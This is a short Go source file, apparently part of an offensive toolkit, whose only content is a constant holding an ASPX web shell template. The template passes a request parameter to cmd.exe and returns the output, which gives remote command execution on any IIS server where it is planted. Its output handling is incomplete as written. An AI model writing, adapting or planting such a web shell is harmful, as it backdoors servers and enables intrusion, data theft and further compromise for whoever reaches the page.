package webshell
const aspxTemplate = `<%@ Page Language="C#" %><% System.Diagnostics.Process p = new System.Diagnostics.Process(); p.StartInfo.FileName = "cmd.exe"; p.StartInfo.Arguments = "/c " + Request["PARAM"]; p.Start(); Response.Write(p.StandardOutput.ReadToEnd()); %>`
